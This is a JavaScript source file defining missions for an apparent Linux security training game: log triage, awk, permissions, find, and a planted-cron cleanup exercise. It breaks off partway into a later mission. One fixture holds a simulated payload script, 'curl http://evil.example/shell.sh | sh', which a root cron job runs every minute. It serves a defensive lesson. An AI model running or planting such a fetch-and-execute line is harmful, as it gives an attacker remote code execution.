// Campaign scenarios. Objective checks read the live session; they do not
// include the solution commands (those live in solutions.js for the test).

import { ANALYST, BASE_PROCS, LAB_NOW, buildFs, peek } from './engine.js';
import { b64encode, sha256 } from './hash.js';

const HINT_COST = 15;

function d(path, mode, uid, gid) {
  return { path, type: 'dir', mode, uid, gid };
}
function f(path, mode, uid, gid, content, mtime) {
  return { path, type: 'file', mode, uid, gid, content, mtime };
}
function link(path, target, uid, gid) {
  return { path, type: 'link', target, mode: 0o777, uid, gid };
}

function base() {
  return [
    d('/', 0o755, 0, 0),
    d('/home', 0o755, 0, 0),
    d('/home/analyst', 0o755, 1000, 1000),
    d('/tmp', 0o1777, 0, 0),
    d('/etc', 0o755, 0, 0),
    d('/var', 0o755, 0, 0),
    d('/var/log', 0o755, 0, 0),
    d('/usr', 0o755, 0, 0),
    d('/usr/bin', 0o755, 0, 0),
    d('/usr/local', 0o755, 0, 0),
    d('/usr/local/bin', 0o755, 0, 0),
    d('/root', 0o700, 0, 0),
    d('/srv', 0o755, 0, 0),
    f('/usr/bin/passwd', 0o4755, 0, 0, '#!/bin/sh\n# legitimate password tool\n'),
    f('/etc/hostname', 0o644, 0, 0, 'academy\n'),
    f('/etc/passwd', 0o644, 0, 0, [
      'root:x:0:0:root:/root:/bin/bash',
      'analyst:x:1000:1000:Analyst:/home/analyst:/bin/bash',
      'deploy:x:1001:1001:Deploy:/home/deploy:/bin/bash',
      'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin',
      '',
    ].join('\n')),
  ];
}

function scenario(extra, procs = BASE_PROCS) {
  return { fs: buildFs(base().concat(extra)), cwd: '/home/analyst', user: ANALYST, procs };
}

function inv(session) {
  return session.transcript.flatMap((t) => t.invocations.map((i) => ({
    ...i,
    line: t.line,
    cwdAfter: t.cwdAfter,
  })));
}

function hasFlag(argv, ch) {
  return argv.some((a) => {
    if (ch === 'a' && (a === '--all' || a === '--almost-all')) return true;
    return a.startsWith('-') && !a.startsWith('--') && a.slice(1).includes(ch);
  });
}

function text(session, path) {
  const node = peek(session, path);
  return node && node.type === 'file' ? node.content : null;
}

function modeOf(session, path) {
  const node = peek(session, path);
  return node ? node.mode & 0o7777 : null;
}

function syslog() {
  const lines = ['Nov 30 00:00:01 academy kernel: BOOTOK kernel start'];
  for (let n = 2; n <= 19; n++) {
    lines.push(`Nov 30 00:00:${String(n).padStart(2, '0')} academy kernel: service tick ${n}`);
  }
  lines.push('Nov 30 00:00:20 academy kernel: SHUTDOWN complete');
  return lines.join('\n') + '\n';
}

function authLog({ ip, decoy, user, from }) {
  const lines = [];
  for (let i = 0; i < 8; i++) {
    lines.push(`Nov 30 02:${String(i).padStart(2, '0')}:01 academy sshd[${2000 + i}]: Failed password for root from ${ip} port ${41000 + i} ssh2`);
  }
  lines.push(`Nov 30 02:08:01 academy sshd[2100]: Failed password for admin from ${decoy} port 42000 ssh2`);
  lines.push(`Nov 30 02:09:11 academy sshd[2101]: Accepted password for ${user} from ${from} port 22 ssh2`);
  lines.push('Nov 30 02:10:00 academy sudo: analyst : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/ls');
  return lines.join('\n') + '\n';
}

const GOOD_KEY = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGoodKey analyst@laptop';
const DEPLOY_KEY = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDeployKey deploy@lab';

export const MISSIONS = [
  {
    id: 'orientation',
    title: 'Orientation',
    tier: 'Recruit',
    xp: 100,
    summary: 'Learn who you are, where you are, and how to read a file.',
    briefing: 'You just landed a shell on the training range. The case notes are somewhere in your home directory. Find them and read the briefing.',
    debrief: 'pwd prints the working directory, ls lists it, cd moves you, and cat prints a file. man ls (or help ls) is the short manual. Almost every later mission is these four ideas plus one new tool.',
    ...scenario([
      f('/home/analyst/readme.txt', 0o644, 1000, 1000, 'Welcome to the lab. Your case notes are in the cases directory.\n'),
      d('/home/analyst/cases', 0o755, 1000, 1000),
      f('/home/analyst/cases/briefing.txt', 0o644, 1000, 1000, 'Operation Lantern\nA training range is online. Confirm you can read this file.\n'),
    ]),
    objectives: [
      {
        id: 'whoami',
        text: 'Print your username',
        hints: ['There is a command that answers "who am I?"', 'Run whoami'],
        explain: 'whoami prints the effective user. On this range you are analyst.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'whoami' && i.stdout.trim() === 'analyst'),
      },
      {
        id: 'pwd',
        text: 'Print the working directory',
        hints: ['The command is three letters: print working directory.', 'Run pwd'],
        explain: 'pwd prints the folder your shell is standing in. A path that starts with / is absolute, measured from the root of the disk.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'pwd' && i.code === 0 && i.stdout.includes('/home/analyst')),
      },
      {
        id: 'man',
        text: 'Open the manual for ls',
        hints: ['man <command> shows a short manual. help does the same here.', 'Run man ls'],
        explain: 'man is how you remind yourself of flags. In this lab, help ls is the same page.',
        check: (s) => inv(s).some((i) => (i.argv[0] === 'man' || i.argv[0] === 'help') && i.argv[1] === 'ls' && i.code === 0),
      },
      {
        id: 'ls',
        text: 'List your home directory and spot the case notes',
        hints: ['ls prints names in the current directory.', 'Run ls and look for readme.txt or cases.'],
        explain: 'ls shows names only. Directories and files look the same until you add -l.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'ls' && i.code === 0 && (i.stdout.includes('readme.txt') || i.stdout.includes('cases'))),
      },
      {
        id: 'cd',
        text: 'Move into the cases directory',
        hints: ['cd means change directory.', 'cd cases'],
        explain: 'cd cases is a relative path: it starts from where you are. cd /home/analyst/cases is the absolute form and works from anywhere.',
        check: (s) => s.transcript.some((t) => t.cwdAfter === '/home/analyst/cases' && t.invocations.some((i) => i.argv[0] === 'cd' && i.code === 0)),
      },
      {
        id: 'cat',
        text: 'Read briefing.txt',
        hints: ['cat prints a whole file.', 'cat briefing.txt once you are inside cases, or cat cases/briefing.txt from home.'],
        explain: 'cat streams the file to the terminal. You should see the words Operation Lantern.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'cat' && i.stdout.includes('Operation Lantern')),
      },
    ],
  },
  {
    id: 'hidden-files',
    title: 'Hidden Files',
    tier: 'Recruit',
    xp: 110,
    summary: 'Names that start with a dot stay out of a normal listing.',
    briefing: 'A token was stashed in your home directory, but ls does not show it. Hidden names start with a dot. Reveal the file and read the token.',
    debrief: 'ls skips dotfiles unless you pass -a (or -la). Attackers love .config, .ssh, and directories named .cache. file tells you what kind of thing a path is before you cat it.',
    ...scenario([
      f('/home/analyst/notes.txt', 0o644, 1000, 1000, 'Nothing to see here. Or is there?\n'),
      f('/home/analyst/.bashrc', 0o644, 1000, 1000, "# analyst bashrc\nalias ll='ls -la'\n"),
      f('/home/analyst/.secret', 0o600, 1000, 1000, 'FLAG{shadow-file}\nThe operator hid the token in a dotfile.\n'),
    ]),
    objectives: [
      {
        id: 'lsa',
        text: 'List hidden names in your home directory',
        hints: ['The flag is -a, alone or combined as -la.', 'Run ls -a'],
        explain: 'ls -a shows . and .. plus every dotfile. -l adds the permission string, owner, and size.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'ls' && hasFlag(i.argv, 'a') && i.stdout.includes('.secret')),
      },
      {
        id: 'file',
        text: 'Identify what .secret is',
        hints: ['file <path> guesses the type.', 'file .secret'],
        explain: 'file reads a little of the contents and tells you "ASCII text", "directory", or "shell script" so you do not cat a binary by surprise.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'file' && i.argv.some((a) => a.endsWith('.secret')) && i.stdout.includes('ASCII text')),
      },
      {
        id: 'read',
        text: 'Read the hidden token',
        hints: ['cat works on dotfiles the same way as normal files.', 'cat .secret'],
        explain: 'The token is FLAG{shadow-file}. Dotfiles are not encrypted. They are just omitted from the default listing.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'cat' && i.stdout.includes('FLAG{shadow-file}')),
      },
    ],
  },
  {
    id: 'pipes',
    title: 'Pipes and Filters',
    tier: 'Recruit',
    xp: 120,
    summary: 'Cut a column, sort it, and collapse duplicates.',
    briefing: 'roster.csv has one person per line: name,team. Some names repeat. Build one pipeline that prints each name once, in order. Then count the lines in the file.',
    debrief: 'A pipe | connects stdout of one command to stdin of the next. cut -d, -f1 keeps the first column, sort orders the lines, and uniq only collapses duplicates that are already adjacent — which is why the sort has to come first. wc -l counts newline characters.',
    ...scenario([
      f('/home/analyst/roster.csv', 0o644, 1000, 1000, 'alice,ops\nbob,ops\nalice,admin\ncarol,sec\n'),
    ]),
    objectives: [
      {
        id: 'pipeline',
        text: 'Print each unique name once, using cut, sort, and uniq',
        hints: [
          'Split on the comma, then sort, then uniq.',
          'cut -d, -f1 roster.csv | sort | uniq',
        ],
        explain: 'The pipeline prints alice, bob, and carol. uniq needs sorted input because it only compares neighboring lines.',
        check: (s) => s.transcript.some((t) => {
          const names = t.invocations.map((i) => i.argv[0]);
          return names.includes('cut') && names.includes('sort') && names.includes('uniq') && t.stdout === 'alice\nbob\ncarol\n';
        }),
      },
      {
        id: 'wc',
        text: 'Count the lines in roster.csv',
        hints: ['wc -l counts lines.', 'wc -l roster.csv'],
        explain: 'wc -l reports 4, one per row. The full wc command also counts words and bytes.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'wc' && hasFlag(i.argv, 'l') && i.stdout.includes('4') && i.stdout.includes('roster.csv')),
      },
    ],
  },
  {
    id: 'read-log',
    title: 'Reading a Log',
    tier: 'Operator',
    xp: 120,
    summary: 'Look at the start, the end, and the length of a log before you read all of it.',
    briefing: 'A service log is at /var/log/syslog. Real logs are long. Check the beginning, the end, and how many lines it has, then open the whole file.',
    debrief: 'head shows the start, tail shows the end, wc -l tells you how big the file is, and less (in this lab) prints the whole thing. On a real host, less would let you scroll without dumping a million lines into the terminal.',
    ...scenario([
      f('/var/log/syslog', 0o644, 0, 0, syslog()),
    ]),
    objectives: [
      {
        id: 'head',
        text: 'Show the first lines, including the boot marker',
        hints: ['head prints the top of a file. -n chooses how many lines.', 'head -n 5 /var/log/syslog'],
        explain: 'The first line contains BOOTOK. Analysts start at the top when they want the boot or the earliest event.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'head' && i.stdout.includes('BOOTOK')),
      },
      {
        id: 'tail',
        text: 'Show the last lines, including the shutdown marker',
        hints: ['tail is the opposite of head.', 'tail -n 5 /var/log/syslog'],
        explain: 'SHUTDOWN complete is the last line. tail is the usual way to see what a service just did.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'tail' && i.stdout.includes('SHUTDOWN')),
      },
      {
        id: 'count',
        text: 'Count the lines in the log',
        hints: ['You already used wc -l on the roster.', 'wc -l /var/log/syslog'],
        explain: 'The log is 20 lines. Knowing the size tells you whether you can cat it or should keep filtering.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'wc' && hasFlag(i.argv, 'l') && i.stdout.includes('20')),
      },
      {
        id: 'less',
        text: 'Open the full log',
        hints: ['less file shows the whole file in this lab.', 'less /var/log/syslog'],
        explain: 'less is the pager you will see on real Linux. Here it prints the file so the phone terminal stays simple.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'less' && i.stdout.includes('BOOTOK') && i.stdout.includes('SHUTDOWN')),
      },
    ],
  },
  {
    id: 'brute-force',
    title: 'Brute Force',
    tier: 'Operator',
    xp: 140,
    summary: 'Find the address that failed SSH the most times.',
    briefing: 'Someone guessed passwords against SSH. The evidence is /var/log/auth.log. Find the IP address responsible for the most "Failed password" lines and save just that address in /home/analyst/attacker.txt.',
    debrief: 'grep prints only the lines you asked for. Counting repeats by eye is enough when one address dominates. echo IP > attacker.txt writes that line into a new file (one > truncates, >> would append). On a real log you would follow with sort | uniq -c | sort -n.',
    ...scenario([
      f('/var/log/auth.log', 0o644, 0, 0, authLog({
        ip: '203.0.113.66',
        decoy: '198.51.100.23',
        user: 'analyst',
        from: '10.0.0.8',
      })),
    ]),
    objectives: [
      {
        id: 'grep',
        text: 'Search the auth log for failed passwords and see the attacking IP',
        hints: [
          'grep PATTERN file prints matching lines.',
          'Try grep "Failed password" /var/log/auth.log and compare the from addresses. For an exact IP, grep -F is safer because a bare dot is a regex.',
        ],
        explain: '203.0.113.66 failed over and over. 198.51.100.23 failed once, and 10.0.0.8 logged in successfully. The noisy address is the brute force.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'grep' && i.stdout.includes('Failed password') && i.stdout.includes('203.0.113.66')),
      },
      {
        id: 'save',
        text: 'Save that IP alone into /home/analyst/attacker.txt',
        hints: [
          'echo writes text. > sends it into a file instead of the screen.',
          'echo 203.0.113.66 > /home/analyst/attacker.txt',
        ],
        explain: 'The file now contains the indicator you would hand to a firewall or a ticket. > creates or replaces the file. >> would have added a line.',
        check: (s) => (text(s, '/home/analyst/attacker.txt') || '').trim() === '203.0.113.66',
      },
    ],
  },
  {
    id: 'shell-vars',
    title: 'One-Liner',
    tier: 'Operator',
    xp: 140,
    summary: 'Store an IP in a variable and count hits with $(...).',
    briefing: 'A new auth log is in /var/log/auth.log. The address to investigate is 203.0.113.80. Put it in a variable named IP, export it, and write /home/analyst/summary.txt containing the hit count and that IP. Use command substitution so the count comes from the log, not from your head.',
    debrief: 'NAME=value sets a shell variable. $IP and ${IP} expand it. Single quotes block expansion; double quotes do not. $(command) runs a command and pastes its output back into the line. export makes the variable show up in env. HOME, USER, and PATH are already set.',
    ...scenario([
      f('/var/log/auth.log', 0o644, 0, 0, Array.from({ length: 5 }, (_, i) => `Nov 30 04:0${i}:01 academy sshd[${3000 + i}]: Failed password for root from 203.0.113.80 port ${51000 + i} ssh2`).join('\n') + '\n'),
    ]),
    objectives: [
      {
        id: 'set',
        text: 'Set IP to 203.0.113.80 and print it',
        hints: ['Assignment has no spaces around the equals sign.', 'IP=203.0.113.80 then echo $IP'],
        explain: 'The shell remembers IP for later commands in this mission. echo $IP prints the value, not the letters $IP.',
        check: (s) => s.vars && s.vars.IP === '203.0.113.80' && inv(s).some((i) => i.argv[0] === 'echo' && i.stdout.includes('203.0.113.80')),
      },
      {
        id: 'builtin',
        text: 'Print $HOME or ${HOME}, and $USER',
        hints: ['HOME and USER already exist. Braces are optional: ${HOME} is the same as $HOME.', 'echo ${HOME} and echo $USER'],
        explain: 'HOME is your home directory and USER is your username. They are exported, so env lists them.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'echo' && i.stdout.includes('/home/analyst')) && inv(s).some((i) => i.argv[0] === 'echo' && i.stdout.trim() === 'analyst'),
      },
      {
        id: 'count',
        text: 'Use $(...) to count matching lines and save "5 203.0.113.80" to summary.txt',
        hints: [
          'grep the variable, pipe to wc -l, and capture it: n=$(grep "$IP" /var/log/auth.log | wc -l)',
          'echo "$n $IP" > /home/analyst/summary.txt',
        ],
        explain: 'Command substitution runs the pipeline and drops the trailing newline. Quoting "$IP" keeps the address one argument. The summary is the note you would paste into a ticket.',
        check: (s) => {
          const body = (text(s, '/home/analyst/summary.txt') || '').replace(/\s+/g, ' ').trim();
          return body.includes('5 203.0.113.80') && s.transcript.some((t) => t.line.includes('$(') || t.line.includes('`'));
        },
      },
      {
        id: 'export',
        text: 'Export IP and show it with env',
        hints: ['export IP marks the variable. env prints exported names.', 'export IP then env'],
        explain: 'env is the environment a new program would inherit. After export, IP=203.0.113.80 is on that list.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'env' && i.stdout.includes('IP=203.0.113.80')),
      },
    ],
  },
  {
    id: 'awk-talkers',
    title: 'Top Talkers',
    tier: 'Operator',
    xp: 150,
    summary: 'Use awk to pull IPs and error lines out of an access log.',
    briefing: 'Each line of /var/log/nginx/access.log is: IP method path status. Find which IP appears most often, save just that address to /home/analyst/top.txt, and write the error lines (status 400 or higher) to /home/analyst/errors.txt with awk.',
    debrief: 'awk walks a file one line at a time. $1 is the first field, NF is how many fields there are, and NR is the line number. A pattern in front of the braces selects lines: $4 >= 400 {print $1, $3, $4}. Pair awk with sort and uniq -c when you want a ranking.',
    ...scenario([
      d('/var/log/nginx', 0o755, 0, 0),
      f('/var/log/nginx/access.log', 0o644, 0, 0, [
        '198.51.100.10 GET /admin 404',
        '198.51.100.10 GET /admin 404',
        '198.51.100.10 GET /login 401',
        '10.0.0.5 GET / 200',
        '198.51.100.10 GET /admin 404',
        '10.0.0.5 GET /health 200',
        '198.51.100.10 GET /admin 404',
        '10.0.0.8 GET /login 401',
        '198.51.100.10 GET /secret 404',
        '',
      ].join('\n')),
    ]),
    objectives: [
      {
        id: 'fields',
        text: 'Print the IP column with awk and rank the counts',
        hints: [
          'awk \'{print $1}\' prints field 1. sort | uniq -c | sort -nr ranks them.',
          'awk \'{print $1}\' /var/log/nginx/access.log | sort | uniq -c | sort -nr',
        ],
        explain: '198.51.100.10 shows up six times. The other addresses show up once or twice. $1 is the IP because the fields are separated by spaces.',
        check: (s) => s.transcript.some((t) => t.invocations.some((i) => i.argv[0] === 'awk' && i.argv.some((a) => a.includes('$1'))) && t.stdout.includes('198.51.100.10') && t.stdout.includes('6')),
      },
      {
        id: 'errors',
        text: 'Use an awk condition to save status 400+ lines to errors.txt',
        hints: [
          'The status is field 4. A pattern in front of the action filters lines.',
          'awk \'$4 >= 400 {print $1, $3, $4}\' /var/log/nginx/access.log > errors.txt',
        ],
        explain: 'The pattern $4 >= 400 keeps the 401 and 404 lines and drops the 200s. print with commas joins the fields with spaces.',
        check: (s) => {
          const body = text(s, '/home/analyst/errors.txt') || '';
          return body.includes('198.51.100.10 /admin 404') && body.includes('401') && !body.includes(' 200');
        },
      },
      {
        id: 'top',
        text: 'Save the top IP alone to /home/analyst/top.txt',
        hints: ['echo the address you ranked first.', 'echo 198.51.100.10 > /home/analyst/top.txt'],
        explain: 'top.txt is the indicator. The count told you which address to write down.',
        check: (s) => (text(s, '/home/analyst/top.txt') || '').trim() === '198.51.100.10',
      },
    ],
  },
  {
    id: 'ip-census',
    title: 'IP Census',
    tier: 'Hunter',
    xp: 160,
    summary: 'Count every source address with an awk array.',
    briefing: 'The access log at /var/log/nginx/access.log is the same shape as before: IP method path status. Count the rows per IP with an awk array and write the counts to /home/analyst/census.txt. One of the addresses appears four times. That address is the one to remember.',
    debrief: 'c[$1]++ creates an associative array. END runs after the last line, and for (ip in c) walks the keys. print c[ip], ip writes the count and the address. That is the usual way to rank talkers without leaving awk.',
    ...scenario([
      d('/var/log/nginx', 0o755, 0, 0),
      f('/var/log/nginx/access.log', 0o644, 0, 0, [
        '203.0.113.10 GET /admin 404',
        '203.0.113.10 GET /admin 404',
        '10.0.0.5 GET / 200',
        '203.0.113.10 GET /login 401',
        '198.51.100.9 GET / 200',
        '203.0.113.10 GET /admin 404',
        '',
      ].join('\n')),
    ]),
    objectives: [
      {
        id: 'array',
        text: 'Use an awk array to count IP addresses into census.txt',
        hints: [
          'Increment with c[$1]++. Print from END with for (ip in c).',
          "awk '{c[$1]++} END {for (ip in c) print c[ip], ip}' /var/log/nginx/access.log > census.txt",
        ],
        explain: 'The array key is the IP and the value is how many times it appeared. 203.0.113.10 was counted four times.',
        check: (s) => {
          const body = text(s, '/home/analyst/census.txt') || '';
          return body.includes('4 203.0.113.10') && inv(s).some((i) => i.argv[0] === 'awk' && i.argv.some((a) => a.includes('for')));
        },
      },
      {
        id: 'note',
        text: 'Save the address counted 4 times to /home/analyst/top-ip.txt',
        hints: ['It is the key whose value is 4.', 'echo 203.0.113.10 > /home/analyst/top-ip.txt'],
        explain: 'top-ip.txt is the indicator you would hand off. The array told you the count. The echo just records the answer.',
        check: (s) => (text(s, '/home/analyst/top-ip.txt') || '').trim() === '203.0.113.10',
      },
    ],
  },
  {
    id: 'triage-script',
    title: 'Triage Script',
    tier: 'Hunter',
    xp: 170,
    summary: 'Write a small bash loop that flags logs containing failed logins.',
    briefing: 'Write an executable script at /home/analyst/triage.sh. It should loop over /var/log/auth.log and, if a file contains the word Failed, write that path to /home/analyst/alert.txt. Run it with ./triage.sh so the execute bit is what lets it start.',
    debrief: 'if and for are shell compound commands. The condition is a command: grep -q is quiet and only reports success or failure through $?. ./triage.sh runs the file in a subshell, and only if it is executable. source would have run it in this shell instead.',
    ...scenario([
      f('/var/log/auth.log', 0o644, 0, 0, 'Failed password for root from 203.0.113.80 port 22 ssh2\nAccepted password for analyst from 10.0.0.8 port 22 ssh2\n'),
    ]),
    objectives: [
      {
        id: 'script',
        text: 'Create triage.sh with a for loop and an if',
        hints: [
          'A one-line script is enough. Quote it so $f is stored for later.',
          "echo 'for f in /var/log/auth.log; do if grep -q Failed \"$f\"; then echo \"$f\" > /home/analyst/alert.txt; fi; done' > triage.sh",
        ],
        explain: 'The file is a program now. for walks the path, if tests grep -q, and echo records the hit.',
        check: (s) => {
          const body = text(s, '/home/analyst/triage.sh') || '';
          return body.includes('for') && body.includes('if') && body.includes('grep');
        },
      },
      {
        id: 'run',
        text: 'Make the script executable and run ./triage.sh',
        hints: ['chmod +x adds the execute bit. ./triage.sh refuses to start without it.', 'chmod +x triage.sh then ./triage.sh'],
        explain: 'The kernel (here, the lab) checks the execute bit before it will run a file by path. alert.txt now names the log that contained Failed.',
        check: (s) => {
          const script = peek(s, '/home/analyst/triage.sh');
          const alert = text(s, '/home/analyst/alert.txt') || '';
          return !!script && (script.mode & 0o111) !== 0 && alert.includes('/var/log/auth.log');
        },
      },
    ],
  },
  {
    id: 'planted-cron',
    title: 'Planted Cron',
    tier: 'Operator',
    xp: 150,
    summary: 'A scheduled job is relaunching a script in /tmp.',
    briefing: 'Persistence often hides in /etc/cron.d. Read the jobs, follow the script path, and delete both the job and the script. Leave the legitimate backup job alone. Deleting root-owned files needs sudo.',
    debrief: 'cron runs commands on a clock, as root if the job says so. The malicious unit called a hidden script under /tmp/.cache. sudo runs one command as root. This lab does not ask for a password. Remember: sudo echo hi > /etc/file does not work, because your shell opens the file before sudo starts. sudo rm does work.',
    ...scenario([
      d('/etc/cron.d', 0o755, 0, 0),
      f('/etc/cron.d/backup', 0o644, 0, 0, '0 2 * * * root /usr/bin/backup\n'),
      f('/etc/cron.d/sysupdate', 0o644, 0, 0, '* * * * * root /tmp/.cache/update.sh\n'),
      d('/tmp/.cache', 0o755, 0, 0),
      f('/tmp/.cache/update.sh', 0o755, 0, 0, '#!/bin/sh\ncurl http://evil.example/shell.sh | sh\n'),
    ]),
    objectives: [
      {
        id: 'read-cron',
        text: 'Read the malicious cron job',
        hints: ['List /etc/cron.d, then cat the job that does not look like a backup.', 'cat /etc/cron.d/sysupdate'],
        explain: 'The sysupdate job runs /tmp/.cache/update.sh every minute as root. The backup job is the legitimate one.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'cat' && i.stdout.includes('/tmp/.cache/update.sh')),
      },
      {
        id: 'read-script',
        text: 'Read the script that job launches',
        hints: ['The path was inside the cron file. cat that path.', 'cat /tmp/.cache/update.sh'],
        explain: 'The script downloads and runs a remote payload. The directory name .cache is hidden from a normal ls of /tmp, but the full path still works.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'cat' && i.stdout.includes('evil.example')),
      },
      {
        id: 'remove',
        text: 'Delete the cron job and the script',
        hints: [
          'rm removes a file. Root owns these, so prefix the command with sudo.',
          'sudo rm /etc/cron.d/sysupdate and sudo rm /tmp/.cache/update.sh',
        ],
        explain: 'Both files are gone, so the next minute will not relaunch the payload. The backup job is still in place.',
        check: (s) => !peek(s, '/etc/cron.d/sysupdate') && !peek(s, '/tmp/.cache/update.sh') && !!peek(s, '/etc/cron.d/backup'),
      },
    ],
  },
  {
    id: 'private-key',
    title: 'Private Key',
    tier: 'Operator',
    xp: 130,
    summary: 'An SSH private key is readable by everyone.',
    briefing: 'Your SSH folder is hidden in home. The private key must be mode 600 (only you can read and write). The public key can stay world-readable.',
    debrief: 'chmod changes permission bits. 600 is rw-------. A private key that is 644 (rw-r--r--) can be copied by any local user. ls -l shows the bits as letters: r read, w write, x execute, in three groups of owner, group, everyone else.',
    ...scenario([
      d('/home/analyst/.ssh', 0o700, 1000, 1000),
      f('/home/analyst/.ssh/id_rsa', 0o644, 1000, 1000, '-----BEGIN OPENSSH PRIVATE KEY-----\nlab-private-key\n-----END OPENSSH PRIVATE KEY-----\n'),
      f('/home/analyst/.ssh/id_rsa.pub', 0o644, 1000, 1000, 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAnalystPub analyst@academy\n'),
    ]),
    objectives: [
      {
        id: 'find-key',
        text: 'List the hidden SSH directory and its files',
        hints: ['Dot directories need ls -a. Then ls -l .ssh to see modes.', 'ls -a and then ls -l .ssh'],
        explain: 'id_rsa is the private key. The listing shows rw-r--r--, which is 644: everyone can read it.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'ls' && i.stdout.includes('id_rsa')),
      },
      {
        id: 'lock',
        text: 'Set the private key to mode 600',
        hints: [
          'chmod takes an octal mode or a symbolic one like u=rw,go=',
          'chmod 600 .ssh/id_rsa',
        ],
        explain: '600 means owner read and write, and no access for the group or anyone else. That is the mode ssh expects on a private key.',
        check: (s) => modeOf(s, '/home/analyst/.ssh/id_rsa') === 0o600,
      },
    ],
  },
  {
    id: 'permissions',
    title: 'Permission Clinic',
    tier: 'Operator',
    xp: 140,
    summary: 'Fix a world-writable web file, script, and drop folder.',
    briefing: 'Three paths in your home are too open. Set www/index.html to 644, www/app.sh to 755, and the dropbox directory to 755. You own them, so sudo is not required.',
    debrief: '644 is the usual file: owner writes, everyone else can read. 755 is the usual directory or script: owner writes, everyone else can read and enter (or execute). 666 and 777 let any account change the file. World-writable web roots are a common way to plant a backdoor.',
    ...scenario([
      d('/home/analyst/www', 0o755, 1000, 1000),
      f('/home/analyst/www/index.html', 0o666, 1000, 1000, '<h1>Lab</h1>\n'),
      f('/home/analyst/www/app.sh', 0o777, 1000, 1000, '#!/bin/sh\necho ok\n'),
      d('/home/analyst/dropbox', 0o777, 1000, 1000),
      f('/home/analyst/dropbox/readme.txt', 0o644, 1000, 1000, 'Drop files here.\n'),
    ]),
    objectives: [
      {
        id: 'html',
        text: 'Make www/index.html mode 644',
        hints: ['ls -l www shows the current modes.', 'chmod 644 www/index.html'],
        explain: '644 is rw-r--r--. Visitors can read the page and only the owner can change it.',
        check: (s) => modeOf(s, '/home/analyst/www/index.html') === 0o644,
      },
      {
        id: 'script',
        text: 'Make www/app.sh mode 755',
        hints: ['Scripts that should run, but not be edited by others, are 755.', 'chmod 755 www/app.sh'],
        explain: '755 is rwxr-xr-x. The owner can edit the script. Everyone else can run it and cannot rewrite it.',
        check: (s) => modeOf(s, '/home/analyst/www/app.sh') === 0o755,
      },
      {
        id: 'dir',
        text: 'Make the dropbox directory mode 755',
        hints: ['chmod works on directories too.', 'chmod 755 dropbox'],
        explain: 'A 777 directory lets any user add, rename, or delete files inside it. 755 lets them enter and read, but only the owner can change the listing.',
        check: (s) => modeOf(s, '/home/analyst/dropbox') === 0o755,
      },
    ],
  },
  {
    id: 'find-bulk',
    title: 'Fresh Tracks',
    tier: 'Hunter',
    xp: 160,
    summary: 'Find a large recent drop, then fix a pile of world-writable files.',
    briefing: 'Something landed in /var/tmp. Find files owned by www-data that are larger than 10 KiB, and files changed in the last day. Then remove other-write from every world-writable file in ~/loose with find -exec. Do not chmod them one by one.',
    debrief: 'find filters combine with AND. -user matches the owner, -size +10k means bigger than 10 KiB, and -mtime -1 means the file changed less than one day ago. -exec runs a command for each hit. {} is replaced by the path, and \\; ends the command. + would pass every path to one command instead.',
    ...scenario([
      d('/var/tmp', 0o1777, 0, 0),
      f('/var/tmp/dump.bin', 0o666, 33, 33, 'A'.repeat(20000), LAB_NOW - 2 * 3600 * 1000),
      f('/var/tmp/old.log', 0o644, 0, 0, 'old log line\n'),
      d('/home/analyst/loose', 0o755, 1000, 1000),
      f('/home/analyst/loose/a.txt', 0o666, 1000, 1000, 'a\n'),
      f('/home/analyst/loose/b.txt', 0o666, 1000, 1000, 'b\n'),
      f('/home/analyst/loose/ok.txt', 0o644, 1000, 1000, 'ok\n'),
    ]),
    objectives: [
      {
        id: 'size',
        text: 'Find www-data files in /var/tmp larger than 10 KiB',
        hints: ['-user names the owner. -size +10k is larger than 10 KiB.', 'find /var/tmp -user www-data -size +10k'],
        explain: 'dump.bin is the drop: owned by the web account and about 20 KB. old.log is small and owned by root, so it stays out of the list.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'find' && i.argv.includes('-user') && i.argv.includes('-size') && i.stdout.includes('/var/tmp/dump.bin') && !i.stdout.includes('old.log')),
      },
      {
        id: 'mtime',
        text: 'Find files under /var/tmp changed in the last day',
        hints: ['-mtime -1 means age less than 1 day. -type f skips directories.', 'find /var/tmp -type f -mtime -1'],
        explain: 'dump.bin was written today. old.log is from yesterday, so -mtime -1 does not list it. Fresh files in a world-writable directory are a common drop spot.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'find' && i.argv.includes('-mtime') && i.stdout.includes('/var/tmp/dump.bin') && !i.stdout.includes('old.log')),
      },
      {
        id: 'exec',
        text: 'Use find -exec to clear other-write on the loose files',
        hints: [
          '-perm -002 matches files other people can write. {} stands for each path. End the command with \\;',
          'find loose -type f -perm -002 -exec chmod o-w {} \\;',
        ],
        explain: 'chmod o-w ran once per world-writable file. a.txt and b.txt are no longer writable by everyone. ok.txt was already 644, so -perm -002 skipped it.',
        check: (s) => {
          const a = peek(s, '/home/analyst/loose/a.txt');
          const b = peek(s, '/home/analyst/loose/b.txt');
          const okf = peek(s, '/home/analyst/loose/ok.txt');
          const used = inv(s).some((i) => i.argv[0] === 'find' && i.argv.includes('-exec') && i.argv.includes('chmod'));
          return used && a && b && okf && (a.mode & 0o002) === 0 && (b.mode & 0o002) === 0 && (okf.mode & 0o777) === 0o644;
        },
      },
    ],
  },
  {
    id: 'sed-redact',
    title: 'Redact',
    tier: 'Hunter',
    xp: 150,
